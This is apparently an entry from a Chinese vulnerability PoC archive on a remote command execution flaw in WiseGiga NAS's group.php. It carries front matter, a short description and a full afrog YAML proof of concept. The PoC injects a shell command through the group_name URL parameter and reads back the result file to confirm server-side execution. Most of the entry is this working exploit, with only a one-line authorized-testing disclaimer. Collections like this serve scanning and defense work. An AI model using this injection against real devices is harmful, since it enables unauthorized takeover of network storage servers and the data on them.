---
title: 'wisegiga-nas-group-php-rce: WiseGiga NAS group.php 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: WiseGiga NAS group php
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wisegiga-nas-group-php-rce.yaml
biupoc_url: https://poc.biu.life/ti/kKNKxpqpb_zvV-gwlK160pcUD4HjxpAkE81k7CXM4Yf_f5qTOd9BQBswomEhKRHH0ebC1FDqSqNFAycKFWUCB6SOpmWe7x5OMaCxnHe0X-8gau65qVoM7AxP6yCOvj8
references:
- https://stack.chaitin.com/poc/detail/1023
- https://zhuanlan.zhihu.com/p/667452296
- https://www.lmboke.com/archives/wisegiga-nasyuan-cheng-ming-ling-zhi-xing-lou-dong
- https://cn-sec.com/archives/1358541.html
- https://cn-sec.com/archives/2525569.html
- https://www.exploit-db.com/exploits/42651
---

# wisegiga-nas-group-php-rce: WiseGiga NAS group.php 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kKNKxpqpb_zvV-gwlK160pcUD4HjxpAkE81k7CXM4Yf_f5qTOd9BQBswomEhKRHH0ebC1FDqSqNFAycKFWUCB6SOpmWe7x5OMaCxnHe0X-8gau65qVoM7AxP6yCOvj8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WiseGiga NAS group php
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WiseGiga NAS group.php文件存在远程命令执行漏洞，攻击者通过发送特定的请求包可以获取服务器权限app="WISEGIGA-NAS"

## PoC

```yaml
id: wisegiga-nas-group-php-rce

info:
  name: WiseGiga NAS group.php 远程命令执行漏洞
  author: zan8in
  severity: critical
  description: |
    WiseGiga NAS group.php文件存在远程命令执行漏洞，攻击者通过发送特定的请求包可以获取服务器权限
    app="WISEGIGA-NAS"
  reference:
    - http://wiki.peiqi.tech/wiki/webapp/WiseGiga/WiseGiga%20NAS%20group.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html

set:
  randstr: randomLowercase(20)
rules:
  r0:
    request:
      method: GET
      path: /admin/group.php?memberid=root&cmd=add&group_name=d;id>{{randstr}}.txt
    expression: response.status == 200 && response.body.bcontains(b'window.open("menu02_02_m.php"')
  r1:
    request:
      method: GET
      path: /admin/{{randstr}}.txt
    expression: response.status == 200 &&  "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_wisegiga-nas-group-php-rce-wisegiga-nas-group-php-远程命令执行漏洞.yaml`](../../pocs/2025/2025_wisegiga-nas-group-php-rce-wisegiga-nas-group-php-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wisegiga-nas-group-php-rce.yaml
- https://stack.chaitin.com/poc/detail/1023
- https://zhuanlan.zhihu.com/p/667452296
- https://www.lmboke.com/archives/wisegiga-nasyuan-cheng-ming-ling-zhi-xing-lou-dong
- https://cn-sec.com/archives/1358541.html
- https://cn-sec.com/archives/2525569.html
- https://www.exploit-db.com/exploits/42651
